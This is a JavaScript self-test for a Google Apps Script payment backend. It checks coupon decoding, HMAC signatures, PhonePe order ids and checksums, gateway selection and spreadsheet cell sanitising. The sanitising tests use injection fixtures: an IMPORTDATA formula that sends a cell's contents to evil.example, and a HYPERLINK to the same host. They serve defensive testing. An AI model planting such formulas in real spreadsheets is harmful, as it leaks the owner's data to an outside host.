/**
 * Runs Code.gs under Node with the Apps Script services stubbed, and checks the
 * things in it that no test in the app can reach: that its coupon decoder agrees
 * with CouponMint in lib/services/coupon_mint.dart, that its signature bytes are
 * the ones PayGateway.paySignature produces, and — since the PhonePe work — that
 * the gateway layer builds the order ids, checksums and state words the provider
 * expects.
 *
 * These are the places where a silent disagreement costs real money — a coupon the
 * app honours and the script refuses stops the sale, a signature mismatch means the
 * app refuses to switch Pro on for a payment that went through, and an order id one
 * character too long means PhonePe refuses every purchase. All of them would
 * otherwise only ever be discovered by a paying customer.
 *
 * WHAT IT CANNOT CHECK, SAID PLAINLY: nothing here talks to PhonePe. The request
 * shapes below are asserted against what this file believes the API wants, not
 * against the API. A live ₹1 purchase, or ?action=paycheck against real
 * credentials, is the only thing that proves that part.
 *
 * Run:  node scripts/apps_script/selftest.js
 * Needs nothing installed. Not part of `flutter test` because it is JavaScript.
 */
'use strict';

const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const SECRET = 'test-secret-for-the-self-check-only';
const props = { SHARED_SECRET: SECRET, MONTHLY_PAISE: '' };

/**
 * A stand-in for the network. `handler` is swapped per test; every call is
 * recorded, which is how the token-caching check counts fetches.
 */
const net = {
  calls: [],
  handler: () => ({ code: 404, body: '{}' }),
  reset(handler) {
    net.calls = [];
    if (handler) net.handler = handler;
  },
};

/** A stand-in for CacheService, with the six-hour ceiling left out as irrelevant. */
const cache = { store: {}, clear: () => { cache.store = {}; } };

/**
 * A stand-in for MailApp. Every send is recorded rather than delivered, which is
 * the only way to check the thing that matters about the reset mail: that nothing
 * a stranger typed reaches the message, and that the two rate limits actually
 * stop it.
 */
const mail = {
  sent: [],
  quota: 100,
  fail: null,
  reset() { mail.sent = []; mail.quota = 100; mail.fail = null; },
};

// --- the Apps Script services this file touches, in miniature ---------------
const sandbox = {
  PropertiesService: {
    getScriptProperties: () => ({
      getProperty: (k) => (props[k] ? String(props[k]) : null),
      // A copy, because _prop() walks it and the script must not be able to
      // reach back into this object and change what a later check sees.
      getProperties: () => Object.assign({}, props),
    }),
  },
  CacheService: {
    getScriptCache: () => ({
      get: (k) => (k in cache.store ? cache.store[k] : null),
      put: (k, v) => { cache.store[k] = String(v); },
    }),
  },
  ScriptApp: {
    getService: () => ({ getUrl: () => 'https://script.google.com/macros/s/AKfyc-test/exec' }),
  },
  HtmlService: {
    XFrameOptionsMode: { DEFAULT: 'DEFAULT' },
    createHtmlOutput: (html) => ({ html, setXFrameOptionsMode: () => ({ html }) }),
  },
  UrlFetchApp: {
    fetch: (url, opts) => {
      net.calls.push({ url, opts: opts || {} });
      const r = net.handler(url, opts || {}) || { code: 404, body: '{}' };
      return {
        getResponseCode: () => r.code,
        getContentText: () => r.body,
      };
    },
  },
  Utilities: {
    // Apps Script hands back Java bytes, i.e. SIGNED. Returning unsigned numbers
    // here would let a missing `& 0xff` pass the self-check and fail in production.
    computeHmacSha256Signature: (message, secret) => {
      const mac = crypto.createHmac('sha256', Buffer.from(secret, 'utf8'));
      mac.update(Buffer.from(message, 'utf8'));
      return Array.from(mac.digest()).map((b) => (b > 127 ? b - 256 : b));
    },
    computeDigest: (algo, message) => {
      const h = crypto.createHash('sha256').update(Buffer.from(message, 'utf8')).digest();
      return Array.from(h).map((b) => (b > 127 ? b - 256 : b));
    },
    DigestAlgorithm: { SHA_256: 'SHA_256' },
    Charset: { UTF_8: 'UTF_8' },
    base64Encode: (s) => Buffer.from(s, 'utf8').toString('base64'),
    // Only ever called with 'Etc/GMT' and 'yyyyMMdd', to date-stamp the daily
    // counter key. Anything else is not worth reproducing here.
    formatDate: (d, tz, fmt) => {
      if (fmt !== 'yyyyMMdd') throw new Error('formatDate stub only knows yyyyMMdd');
      return d.toISOString().slice(0, 10).replace(/-/g, '');
    },
  },
  MailApp: {
    sendEmail: (opts) => {
      if (mail.fail) throw new Error(mail.fail);
      mail.sent.push(opts);
      mail.quota -= 1;
    },
    getRemainingDailyQuota: () => mail.quota,
  },
  SpreadsheetApp: {},
  LockService: {},
  ContentService: { MimeType: { JSON: 'application/json' }, createTextOutput: (t) => ({ setMimeType: () => t }) },
  console,
};

const src = fs.readFileSync(path.join(__dirname, 'Code.gs'), 'utf8');
vm.createContext(sandbox);
vm.runInContext(src, sandbox, { filename: 'Code.gs' });

// --- an independent mint, mirroring CouponMint._encode ----------------------
// BigInt on purpose: the Dart side does this in 64-bit ints, and doing it here in
// doubles would reproduce whatever rounding bug it is meant to catch.
const ALPHABET = '0123456789ABCDEFGHJKMNPQRSTVWXYZ';

function tag37(message) {
  const mac = crypto.createHmac('sha256', Buffer.from(SECRET, 'utf8'));
  mac.update(Buffer.from(message, 'utf8'));
  const b = mac.digest();
  let v = 0n;
  for (let i = 0; i < 8; i++) v = (v << 8n) | BigInt(b[i]);
  return v & ((1n << 37n) - 1n);
}

function mint(email, percent, days) {
  const who = email.trim().toLowerCase();
  const value = (BigInt(percent) << 53n) | (BigInt(days) << 37n) | tag37(`coupon-v1|${who}|${percent}|${days}`);
  let out = '';
  for (let i = 0; i < 12; i++) {
    out += ALPHABET[Number((value >> BigInt((11 - i) * 5)) & 31n)];
  }
  return out.replace(/(.{4})(?=.)/g, '$1-'); // the display form, groups of four
}

const dayNumber = (d) => Math.floor(Date.UTC(d.getUTCFullYear(), d.getUTCMonth(), d.getUTCDate()) / 86400000);
const inDays = (n) => dayNumber(new Date(Date.now() + n * 86400000));

let failed = 0;
function check(name, got, want) {
  const ok = JSON.stringify(got) === JSON.stringify(want);
  if (!ok) failed++;
  console.log(`${ok ? 'ok  ' : 'FAIL'}  ${name}${ok ? '' : `  (got ${JSON.stringify(got)}, want ${JSON.stringify(want)})`}`);
}

// --- coupons ----------------------------------------------------------------
const buyer = 'ramesh@example.com';
const live = inDays(30);

check('a minted 50% coupon verifies', sandbox._couponPercent(mint(buyer, 50, live), buyer), 50);
check('1% — the smallest', sandbox._couponPercent(mint(buyer, 1, live), buyer), 1);
check('100% — the largest', sandbox._couponPercent(mint(buyer, 100, live), buyer), 100);
check('every percentage round-trips', (() => {
  for (let p = 1; p <= 100; p++) {
    if (sandbox._couponPercent(mint(buyer, p, live), buyer) !== p) return p;
  }
  return 'all';
})(), 'all');

check('another account is refused', sandbox._couponPercent(mint(buyer, 50, live), 'someone.else@example.com'), 0);
check('case and spacing in the email do not matter',
  sandbox._couponPercent(mint(buyer, 50, live), '  Ramesh@Example.COM '), 50);
check('lower case typed by the buyer is accepted',
  sandbox._couponPercent(mint(buyer, 25, live).toLowerCase(), buyer), 25);
check('O for 0 and l for 1 are forgiven', (() => {
  const code = mint(buyer, 40, live);
  const typed = code.replace(/0/g, 'O').replace(/1/g, 'l');
  return sandbox._couponPercent(typed, buyer);
})(), 40);
check('the dashes are optional', sandbox._couponPercent(mint(buyer, 40, live).replace(/-/g, ''), buyer), 40);
check('spaces instead of dashes', sandbox._couponPercent(mint(buyer, 40, live).replace(/-/g, ' '), buyer), 40);

check('one changed character is refused', (() => {
  const raw = mint(buyer, 50, live).replace(/-/g, '');
  const at = ALPHABET.indexOf(raw[11]);
  const swapped = raw.slice(0, 11) + ALPHABET[(at + 1) % 32];
  return sandbox._couponPercent(swapped, buyer);
})(), 0);
check('an expired coupon is refused', sandbox._couponPercent(mint(buyer, 50, inDays(-3)), buyer), 0);
check('today is still valid', sandbox._couponPercent(mint(buyer, 50, inDays(0)), buyer), 50);
check('a made-up code is refused', sandbox._couponPercent('ABCD-EFGH-JKMN', buyer), 0);
check('a short code is refused', sandbox._couponPercent('ABCD-EFGH', buyer), 0);
check('an empty code is refused', sandbox._couponPercent('', buyer), 0);

// The 60-bit hazard, made explicit: a coupon whose tag has its high bits set is
// the one a `value = value * 32 + i` decoder gets wrong, because the result stops
// being an exact integer past 2^53.
check('a coupon with a full-width tag verifies', (() => {
  for (let p = 1; p <= 100; p++) {
    for (let d = live; d < live + 40; d++) {
      if (tag37(`coupon-v1|${buyer}|${p}|${d}`) > (1n << 36n)) {
        return sandbox._couponPercent(mint(buyer, p, d), buyer) === p ? 'verified' : `lost p=${p} d=${d}`;
      }
    }
  }
  return 'none found';
})(), 'verified');

// --- pricing ----------------------------------------------------------------
const gross = (m) => 399900 * m;
check('one month, no coupon', sandbox._priceFor(1, '', buyer).paise, gross(1));
check('twelve months, no coupon', sandbox._priceFor(12, '', buyer).paise, gross(12));
check('50% off twelve months', sandbox._priceFor(12, mint(buyer, 50, live), buyer).paise, gross(12) / 2);
check('100% off is zero', sandbox._priceFor(3, mint(buyer, 100, live), buyer).paise, 0);
check('a coupon for someone else stops the sale',
  sandbox._priceFor(3, mint('other@example.com', 50, live), buyer).problem, 'coupon-refused');
check('a coupon with no email stops the sale',
  sandbox._priceFor(3, mint(buyer, 50, live), '').problem, 'coupon-needs-email');
// The rounding that has to agree with AccountRepo._discountPaise: 33% of ₹3,999
// is 131,967 paise exactly, and 7% of one month is 27,993 — both round cleanly,
// so the test that matters is one that does not.
check('the discount rounds the same way as the app', (() => {
  const bad = [];
  for (let p = 1; p <= 100; p++) {
    for (const m of [1, 3, 6, 12]) {
      const g = gross(m);
      const dart = Math.round(g * p / 100); // (gross * percent / 100).round()
      const got = sandbox._priceFor(m, mint(buyer, p, live), buyer).paise;
      if (got !== g - dart) bad.push(`${p}%/${m}m`);
    }
  }
  return bad.length ? bad : 'all agree';
})(), 'all agree');

// --- signatures -------------------------------------------------------------
const hmacHex = (prefix, message) =>
  crypto.createHmac('sha256', Buffer.from(SECRET, 'utf8')).update(Buffer.from(prefix + message, 'utf8')).digest('hex');

check('_paySign matches PayGateway.paySignature',
  sandbox._paySign('paystatus|pay_123|paid|399900|pay_Nq8x'),
  hmacHex('pay-v1|', 'paystatus|pay_123|paid|399900|pay_Nq8x'));
check('a status signature is accepted',
  sandbox._paySignatureOk('pay_123', hmacHex('pay-v1|', 'pay_123')), true);
check('upper-case hex is accepted',
  sandbox._paySignatureOk('pay_123', hmacHex('pay-v1|', 'pay_123').toUpperCase()), true);
check('an event signature is not a pay signature',
  sandbox._paySignatureOk('pay_123', hmacHex('event-v1|', 'pay_123')), false);
check('no signature is refused', sandbox._paySignatureOk('pay_123', ''), false);
check('_signatureOk matches eventSignature',
  sandbox._signatureOk('{"id":"e1"}', hmacHex('event-v1|', '{"id":"e1"}')), true);
check('a pay signature is not an event signature',
  sandbox._signatureOk('{"id":"e1"}', hmacHex('pay-v1|', '{"id":"e1"}')), false);

// A rupee amount is signed as the digits the app sends, so anything that changed
// the number's spelling — a trailing .0 — would break every activation.
check('the amount is signed as plain digits',
  sandbox._paySign('paystatus|r|paid|' + 399900 + '|p'), hmacHex('pay-v1|', 'paystatus|r|paid|399900|p'));

// --- which gateway, from which properties -----------------------------------
//
// The owner pastes whatever their dashboard showed them and this script works out
// the rest, so the working-out is worth asserting: a wrong guess here means the
// script signs a v1 request with a v2 secret and every purchase is refused.

/** Runs `fn` with only these gateway properties set, then puts them all back. */
function withProps(extra, fn) {
  const gw = ['PHONEPE_CLIENT_ID', 'PHONEPE_CLIENT_SECRET', 'PHONEPE_CLIENT_VERSION',
    'PHONEPE_MERCHANT_ID', 'PHONEPE_SALT_KEY', 'PHONEPE_SALT_INDEX',
    'RAZORPAY_KEY_ID', 'RAZORPAY_KEY_SECRET', 'PHONEPE_ENV',
    'PHONEPE_OAUTH_BASE', 'PHONEPE_PG_BASE', 'PHONEPE_HERMES_BASE'];
  const saved = {};
  gw.forEach((k) => { saved[k] = props[k]; delete props[k]; });
  Object.keys(extra).forEach((k) => { props[k] = extra[k]; });
  cache.clear();
  // _prop() memoises the whole property map for the life of one invocation, which
  // in production is one request. Here the whole file is one "invocation", so the
  // memo has to be dropped by hand or every check after the first would read the
  // properties the first one happened to set.
  sandbox._PROP_CACHE = null;
  try {
    return fn();
  } finally {
    gw.forEach((k) => { delete props[k]; if (saved[k] !== undefined) props[k] = saved[k]; });
    cache.clear();
    sandbox._PROP_CACHE = null;
  }
}

const V2 = { PHONEPE_CLIENT_ID: 'SU2506TEST01', PHONEPE_CLIENT_SECRET: 'sec-v2', PHONEPE_CLIENT_VERSION: '1' };
const V1 = { PHONEPE_MERCHANT_ID: 'SITEBAHIONLINE', PHONEPE_SALT_KEY: '0f1e2d3c-4b5a', PHONEPE_SALT_INDEX: '1' };
const RZP = { RAZORPAY_KEY_ID: 'rzp_live_abc', RAZORPAY_KEY_SECRET: 'sec-rzp' };

check('no credentials means no gateway', withProps({}, () => sandbox._gwKeys()), null);
check('a client id picks the v2 API',
  withProps(V2, () => { const k = sandbox._gwKeys(); return [k.provider, k.api]; }), ['phonepe', 'v2']);
check('a salt key picks the v1 API',
  withProps(V1, () => { const k = sandbox._gwKeys(); return [k.provider, k.api]; }), ['phonepe', 'v1']);
check('Razorpay keys still work',
  withProps(RZP, () => sandbox._gwKeys().provider), 'razorpay');
check('PhonePe wins when both are filled in, because that is the one asked for',
  withProps(Object.assign({}, V2, RZP), () => sandbox._gwKeys().provider), 'phonepe');
check('half a credential pair is no credential',
  withProps({ PHONEPE_CLIENT_ID: 'SU25' }, () => sandbox._gwKeys()), null);
check('a client version left out defaults to 1',
  withProps({ PHONEPE_CLIENT_ID: 'SU25', PHONEPE_CLIENT_SECRET: 's' },
    () => sandbox._gwKeys().clientVersion), '1');
check('surrounding spaces from a paste are trimmed off',
  withProps({ PHONEPE_CLIENT_ID: '  SU25  ', PHONEPE_CLIENT_SECRET: ' s ' },
    () => sandbox._gwKeys().clientId), 'SU25');

check('only Razorpay can hand a page back',
  [withProps(V2, () => sandbox._gwReusable(sandbox._gwKeys())),
    withProps(RZP, () => sandbox._gwReusable(sandbox._gwKeys()))], [false, true]);

// --- the order id -----------------------------------------------------------
//
// PhonePe's merchantOrderId is limited in length and to [A-Za-z0-9_-], and the
// app's reference is forty hex characters. Getting this wrong means every single
// purchase is refused, which is why it is checked to the character.

const REF = 'a1b2c3d4e5f60718293a4b5c6d7e8f9012345678'; // forty, like a real one
check('an order id fits PhonePe\'s limit at attempt 1',
  sandbox._ppOrderId(REF, 1).length <= 38, true);
check('and still fits at attempt 99', sandbox._ppOrderId(REF, 99).length <= 38, true);
check('it uses only characters PhonePe accepts',
  /^[A-Za-z0-9_-]+$/.test(sandbox._ppOrderId(REF, 1)), true);
check('it is deterministic, so no mapping has to be stored',
  sandbox._ppOrderId(REF, 2), sandbox._ppOrderId(REF, 2));
check('each attempt gets its own id',
  sandbox._ppOrderId(REF, 1) === sandbox._ppOrderId(REF, 2), false);
check('two purchases never collide', (() => {
  const seen = new Set();
  for (let i = 0; i < 500; i++) {
    // Refs differ in their first characters as well as their last, because only
    // the first thirty are kept.
    const ref = crypto.createHash('sha1').update('ref' + i).digest('hex');
    const id = sandbox._ppOrderId(ref, 1);
    if (seen.has(id)) return 'collision at ' + i;
    seen.add(id);
  }
  return 'all distinct';
})(), 'all distinct');
check('a reference with punctuation in it still yields a legal id',
  /^[A-Za-z0-9_-]+$/.test(sandbox._ppOrderId('ab/cd+ef=gh ij', 1)), true);

// --- the v1 checksum --------------------------------------------------------
//
// X-VERIFY is the whole of v1's authentication. If this disagrees with PhonePe by
// one byte, every request is refused; if it were ever computed over the wrong
// string, a request could be accepted that was not the one signed.
check('X-VERIFY is sha256(payload + path + salt) + ### + index', withProps(V1, () => {
  const keys = sandbox._gwKeys();
  const message = 'eyJhIjoxfQ==/pg/v1/pay';
  const want = crypto.createHash('sha256')
    .update(Buffer.from(message + '0f1e2d3c-4b5a', 'utf8')).digest('hex') + '###1';
  return sandbox._pp1Verify(keys, message) === want ? 'matches' : sandbox._pp1Verify(keys, message);
}), 'matches');
check('the salt index is carried through, not assumed',
  withProps(Object.assign({}, V1, { PHONEPE_SALT_INDEX: '4' }),
    () => sandbox._pp1Verify(sandbox._gwKeys(), 'x').slice(-4)), '###4');
check('the checksum is lower-case hex of the full digest',
  withProps(V1, () => /^[0-9a-f]{64}###1$/.test(sandbox._pp1Verify(sandbox._gwKeys(), 'x'))), true);

// --- hosts ------------------------------------------------------------------
check('live is the default', withProps(V2, () => sandbox._ppHost('PG')),
  'https://api.phonepe.com/apis/pg');
check('test points somewhere else entirely',
  withProps(Object.assign({}, V2, { PHONEPE_ENV: 'test' }), () => sandbox._ppHost('PG')) ===
  'https://api.phonepe.com/apis/pg', false);
check('a property overrides the built-in URL, so a moved host is a paste not a patch',
  withProps(Object.assign({}, V2, { PHONEPE_PG_BASE: 'https://elsewhere.example/pg/' }),
    () => sandbox._ppHost('PG')), 'https://elsewhere.example/pg');
check('the redirect is this script\'s own done page',
  sandbox._ppRedirect(), 'https://script.google.com/macros/s/AKfyc-test/exec?action=done');

// --- state words ------------------------------------------------------------
//
// The single most expensive mistake available in this file is calling something
// paid that is not.
check('COMPLETED is the only word that means paid', (() => {
  const words = ['PENDING', 'FAILED', 'CREATED', 'DECLINED', '', 'completed ', 'COMPLETE'];
  const wrong = words.filter((w) => sandbox._ppShape(w, 100, 'p', 'o').status === 'paid');
  return wrong.length ? wrong : 'none of them';
})(), 'none of them');
check('COMPLETED is paid', sandbox._ppShape('COMPLETED', 399900, 'T1', 'o').status, 'paid');
check('lower case from the wire is still paid',
  sandbox._ppShape('completed', 1, 'T1', 'o').status, 'paid');
check('an amount is only reported once it is paid',
  [sandbox._ppShape('PENDING', 399900, '', 'o').amount_paid,
    sandbox._ppShape('COMPLETED', 399900, '', 'o').amount_paid], [0, 399900]);
check('FAILED is offered the page again rather than treated as walking away',
  sandbox._ppShape('FAILED', 0, '', 'o').status, 'expired');
check('PENDING keeps the app waiting', sandbox._ppShape('PENDING', 0, '', 'o').status, 'created');

// --- looking for a payment across attempts ----------------------------------
//
// _ppFind is stubbed at the single-order level: what is being checked is the
// search order, which is the part that decides whether a payer who paid the older
// of two open pages gets what they paid for.
function stubStatus(map) {
  sandbox._pp2Status = (keys, orderId) => (map[orderId] ? sandbox._ppShape(map[orderId], 399900, 'txn', orderId) : null);
}
const id = (n) => sandbox._ppOrderId(REF, n);

check('the newest attempt is what is reported while nothing is paid',
  withProps(V2, () => {
    stubStatus({ [id(1)]: 'PENDING', [id(2)]: 'PENDING' });
    return sandbox._ppFind(sandbox._gwKeys(), REF, 2).attempt;
  }), 2);
check('a payment on an OLDER page is still found, because the money is real',
  withProps(V2, () => {
    stubStatus({ [id(1)]: 'COMPLETED', [id(2)]: 'PENDING' });
    const got = sandbox._ppFind(sandbox._gwKeys(), REF, 2);
    return [got.status, got.attempt];
  }), ['paid', 1]);
check('a paid newest attempt stops the search immediately',
  withProps(V2, () => {
    stubStatus({ [id(3)]: 'COMPLETED' });
    net.reset();
    const got = sandbox._ppFind(sandbox._gwKeys(), REF, 3);
    return [got.status, got.attempt];
  }), ['paid', 3]);
check('nothing found at all is null, which the caller reads as pending',
  withProps(V2, () => { stubStatus({}); return sandbox._ppFind(sandbox._gwKeys(), REF, 2); }), null);
check('a zero attempt count still asks about the first page',
  withProps(V2, () => {
    stubStatus({ [id(1)]: 'COMPLETED' });
    return sandbox._ppFind(sandbox._gwKeys(), REF, 0).status;
  }), 'paid');
check('the look-back is bounded, so a long-abandoned purchase cannot spend the quota',
  withProps(V2, () => {
    const asked = [];
    sandbox._pp2Status = (keys, orderId) => { asked.push(orderId); return null; };
    sandbox._ppFind(sandbox._gwKeys(), REF, 40);
    return asked.length;
  }), 3);

// Put the real one back before anything else uses it.
delete sandbox._pp2Status;
vm.runInContext(src, sandbox, { filename: 'Code.gs' });

// --- the token, and the quota it protects -----------------------------------
const tokenReply = (secondsLeft) => JSON.stringify({
  access_token: 'tok-' + secondsLeft,
  token_type: 'O-Bearer',
  expires_at: Math.floor(Date.now() / 1000) + secondsLeft,
});

check('a token is fetched once and then re-used', withProps(V2, () => {
  net.reset(() => ({ code: 200, body: tokenReply(3600) }));
  const keys = sandbox._gwKeys();
  const first = sandbox._pp2Token(keys).token;
  for (let i = 0; i < 20; i++) sandbox._pp2Token(keys);
  // 150 status polls per purchase; a token fetch per poll would spend a whole
  // day's UrlFetchApp allowance on a handful of sales.
  return [first, net.calls.length];
}), ['tok-3600', 1]);

check('the token request is form-encoded, which is what that endpoint takes',
  withProps(V2, () => {
    net.reset(() => ({ code: 200, body: tokenReply(3600) }));
    sandbox._pp2Token(sandbox._gwKeys());
    const p = net.calls[0].opts.payload;
    return [typeof p, p.grant_type, p.client_version];
  }), ['object', 'client_credentials', '1']);

check('refused credentials are reported, not cached',
  withProps(V2, () => {
    net.reset(() => ({ code: 401, body: '{"code":"KEY_NOT_CONFIGURED","message":"no"}' }));
    const keys = sandbox._gwKeys();
    const a = sandbox._pp2Token(keys);
    sandbox._pp2Token(keys);
    return [!!a.error, net.calls.length];
  }), [true, 2]);

check('an expiry already in the past does not produce a negative cache life',
  withProps(V2, () => {
    net.reset(() => ({ code: 200, body: tokenReply(-100) }));
    return !!sandbox._pp2Token(sandbox._gwKeys()).token;
  }), true);

// --- creating a checkout page -----------------------------------------------
check('a v2 create sends the amount, the order id and a redirect', withProps(V2, () => {
  net.reset((url) => (/oauth/.test(url)
    ? { code: 200, body: tokenReply(3600) }
    : { code: 200, body: JSON.stringify({ orderId: 'OMO123', state: 'PENDING', redirectUrl: 'https://mercury.phonepe.com/transact/pg?token=x' }) }));
  const made = sandbox._gwCreateLink(sandbox._gwKeys(),
    { ref: REF, attempt: 1, paise: 399900, months: 3, account: 'acc-1', coupon: '' });
  const sent = JSON.parse(net.calls[1].opts.payload);
  return [made.short_url.slice(0, 32), made.id, sent.amount, sent.merchantOrderId,
    sent.paymentFlow.type, !!sent.paymentFlow.merchantUrls.redirectUrl];
}), ['https://mercury.phonepe.com/tran', sandbox._ppOrderId(REF, 1), 399900,
  sandbox._ppOrderId(REF, 1), 'PG_CHECKOUT', true]);

check('a duplicate order id is reported as re-usable, not as a dead end',
  withProps(V2, () => {
    net.reset((url) => (/oauth/.test(url)
      ? { code: 200, body: tokenReply(3600) }
      : { code: 400, body: '{"code":"BAD_REQUEST","message":"Duplicate merchantOrderId"}' }));
    const r = sandbox._gwCreateLink(sandbox._gwKeys(), { ref: REF, attempt: 1, paise: 1, months: 1 });
    return [r.error, r.duplicate];
  }), ['ref-used', true]);

check('a create that returns no page is an error, not an empty success',
  withProps(V2, () => {
    net.reset((url) => (/oauth/.test(url)
      ? { code: 200, body: tokenReply(3600) }
      : { code: 200, body: '{"orderId":"O1","state":"PENDING"}' }));
    return sandbox._gwCreateLink(sandbox._gwKeys(), { ref: REF, attempt: 1, paise: 1, months: 1 }).error;
  }), 'gateway-gave-no-page');

check('a v1 create base64s the payload and signs the path', withProps(V1, () => {
  net.reset(() => ({
    code: 200,
    body: JSON.stringify({ success: true, code: 'PAYMENT_INITIATED', data: { instrumentResponse: { redirectInfo: { url: 'https://mercury.phonepe.com/x' } } } }),
  }));
  const made = sandbox._gwCreateLink(sandbox._gwKeys(),
    { ref: REF, attempt: 1, paise: 399900, months: 1, account: 'acc-1', phone: '9327198035' });
  const wire = JSON.parse(net.calls[0].opts.payload);
  const inner = JSON.parse(Buffer.from(wire.request, 'base64').toString('utf8'));
  const want = sandbox._pp1Verify(sandbox._gwKeys(), wire.request + '/pg/v1/pay');
  return [made.short_url, inner.amount, inner.merchantTransactionId, inner.paymentInstrument.type,
    inner.mobileNumber, net.calls[0].opts.headers['X-VERIFY'] === want];
}), ['https://mercury.phonepe.com/x', 399900, sandbox._ppOrderId(REF, 1), 'PAY_PAGE', '9327198035', true]);

check('a phone number that is not one is left out rather than sent wrong',
  withProps(V1, () => {
    net.reset(() => ({ code: 200, body: JSON.stringify({ success: true, data: { instrumentResponse: { redirectInfo: { url: 'u' } } } }) }));
    sandbox._gwCreateLink(sandbox._gwKeys(), { ref: REF, attempt: 1, paise: 1, months: 1, phone: '12345' });
    const inner = JSON.parse(Buffer.from(JSON.parse(net.calls[0].opts.payload).request, 'base64').toString('utf8'));
    return 'mobileNumber' in inner;
  }), false);

check('a v1 failure carrying success:false is a failure even at HTTP 200',
  withProps(V1, () => {
    net.reset(() => ({ code: 200, body: '{"success":false,"code":"AUTHORIZATION_FAILED"}' }));
    return sandbox._gwCreateLink(sandbox._gwKeys(), { ref: REF, attempt: 1, paise: 1, months: 1 }).error;
  }), 'AUTHORIZATION_FAILED');

// --- what a refusal is allowed to say ---------------------------------------
//
// This string reaches a stranger's phone as an error message, so it is a place a
// secret could leak by accident.
check('only the code and the message are passed on', sandbox._ppWhy(
  { code: 'BAD_REQUEST', message: 'amount too small', clientSecret: 'sec-v2', token: 'tok' }, 400, 'create'),
  'BAD_REQUEST: amount too small');
check('a body with nothing readable in it still names the stage',
  sandbox._ppWhy({}, 503, 'auth'), 'gateway-auth-503');
check('a repeated code is not said twice',
  sandbox._ppWhy({ code: 'X', message: 'X' }, 400, 'create'), 'X');
check('a very long message is cut, so an error toast stays a toast',
  sandbox._ppWhy({ message: 'x'.repeat(900) }, 400, 'create').length <= 200, true);

// --- the page the payer lands on --------------------------------------------
check('the done page says to go back to the app',
  /Go back to SITEBAHI/.test(sandbox._donePage({ parameter: {} }).html), true);
check('a failed payment says nothing was charged',
  /Nothing was charged/.test(sandbox._donePage({ parameter: { code: 'FAILED' } }).html), true);
check('it never carries the reference, because it is not evidence of anything',
  sandbox._donePage({ parameter: { code: 'SUCCESS', ref: REF } }).html.indexOf(REF), -1);

// --- what is safe to put in a cell ------------------------------------------
//
// The attack these guard against is not against this script; it is against the
// owner, who opens their own spreadsheet and has Google fetch a URL a stranger
// chose. A sign-up name is the delivery mechanism, and nothing upstream can catch
// it: the event is correctly signed by a real install.
const FORMULA = '=IMPORTDATA("https://evil.example/c?x="&A2)';
const TAB = String.fromCharCode(9);
const LF = String.fromCharCode(10);
const CR = String.fromCharCode(13);

check('a formula in a name is stored as text, not run',
  sandbox._cell(FORMULA), "'" + FORMULA);
check('every character Sheets treats as the start of a formula is caught',
  ['=1+1', '+1', '-1', '@SUM(A1)'].every((v) => sandbox._cell(v)[0] === "'"), true);
check('leading whitespace does not smuggle one past',
  ['  =1+1', TAB + '=1+1', LF + '=1+1'].every((v) => sandbox._cell(v)[0] === "'"), true);
check('an ordinary name is left exactly as it was typed',
  sandbox._cell('Ramesh Patel'), 'Ramesh Patel');
check('an email is not mistaken for a formula, so nothing is prefixed',
  sandbox._cell('ramesh@example.com'), 'ramesh@example.com');
check('a minus inside a value is not the start of one either',
  sandbox._cell('Site A - Block 2'), 'Site A - Block 2');
check('control characters are stripped, so one row cannot look like several',
  sandbox._cell('Ram' + CR + LF + 'esh' + TAB), 'Ramesh');
check('a cell cannot be made enormous by the device that sends it',
  sandbox._cell('x'.repeat(5000)).length <= 301, true);
check('the raw column gets a bigger cap, because holding the payload is its job',
  sandbox._cell('x'.repeat(9000), 6000).length, 6001);
check('numbers, booleans and dates go in as themselves', [
  sandbox._cell(399900), sandbox._cell(true), sandbox._cell(new Date(1)).getTime(),
].join('|'), '399900|true|1');
check('nothing at all becomes an empty cell, not the word undefined',
  sandbox._cell(undefined) + sandbox._cell(null), '');

// A row assembled the way doPost assembles one, from an event that is trying it on.
{
  const hostile = {
    id: 'ev1', event: 'signup', name: FORMULA,
    email: '=HYPERLINK("https://evil.example","Click")',
    phone: '9327198035', at: 1788000000000,
  };
  const row = sandbox._row(hostile);
  const at = (c) => row[sandbox.COLUMNS.indexOf(c)];
  check('a hostile event reaches the sheet with both formulas defused',
    [at('name')[0], at('email')[0]].join(''), "''");
  check('the honest fields on that same row are untouched',
    [at('event'), at('phone'), at('at')].join('|'), 'signup|9327198035|1788000000000');
  check('the raw column is a string, so the payload is still readable in the sheet',
    typeof at('raw'), 'string');
}

check('the dedup look-back is bounded, so a big sheet still accepts a sign-up',
  sandbox.SEEN_LOOKBACK > 0 && sandbox.SEEN_LOOKBACK <= 5000, true);

// --- properties survive a human pasting into a web form --------------------
//
// Every one of these is a real way to get Script Properties wrong, and all of
// them look correct in the Apps Script UI afterwards. The stakes are not even:
// a mistyped OWNER_KEY locks the owner out and is obvious, while a SHARED_SECRET
// that did not land turns signature checking off and looks like everything
// working. That asymmetry is why the repair is in _prop and not in a doc note.
{
  const NBSP = String.fromCharCode(160);
  const ZWSP = String.fromCharCode(8203);
  const restore = Object.assign({}, props);
  const only = (obj) => {
    Object.keys(props).forEach((k) => delete props[k]);
    Object.assign(props, obj);
    sandbox._PROP_CACHE = null;
  };

  only({ 'SHARED_SECRET ': 'abc' });
  check('a trailing space in the property NAME still finds the value',
    sandbox._prop('SHARED_SECRET'), 'abc');

  only({ ' owner_key': 'k' });
  check('a leading space and the wrong case both still find it',
    sandbox._prop('OWNER_KEY'), 'k');

  only({ SHARED_SECRET: '  abc\n' });
  check('a newline dragged in with a pasted value is trimmed off',
    sandbox._prop('SHARED_SECRET'), 'abc');

  only({ SHARED_SECRET: NBSP + 'abc' + ZWSP });
  check('the invisible spaces a copy-paste drags along are trimmed too',
    sandbox._prop('SHARED_SECRET'), 'abc');

  only({ SHARED_SECRET: '   ' });
  check('a property saved as nothing but spaces counts as not set',
    sandbox._prop('SHARED_SECRET'), null);

  only({});
  check('a property that was never added reads as null, not as undefined',
    sandbox._prop('SHARED_SECRET'), null);

  only({ OWNER_KEY: 'k', SHARED_SECRET: 's' });
  check('propcheck says ok when both required properties are there',
    JSON.parse(sandbox._propCheck()).ok, true);
  check('propcheck reports lengths, never the values themselves',
    JSON.stringify(JSON.parse(sandbox._propCheck()).properties)
      .indexOf('"k"') === -1, true);

  only({ OWNER_KEY: 'k' });
  const report = JSON.parse(sandbox._propCheck());
  check('propcheck names the missing property instead of hinting at one',
    report.missing.join(','), 'SHARED_SECRET');
  check('propcheck says out loud that signatures are not being checked',
    report.signaturesChecked, false);

  only({ 'OWNER_KEY ': 'k', SHARED_SECRET: 's' });
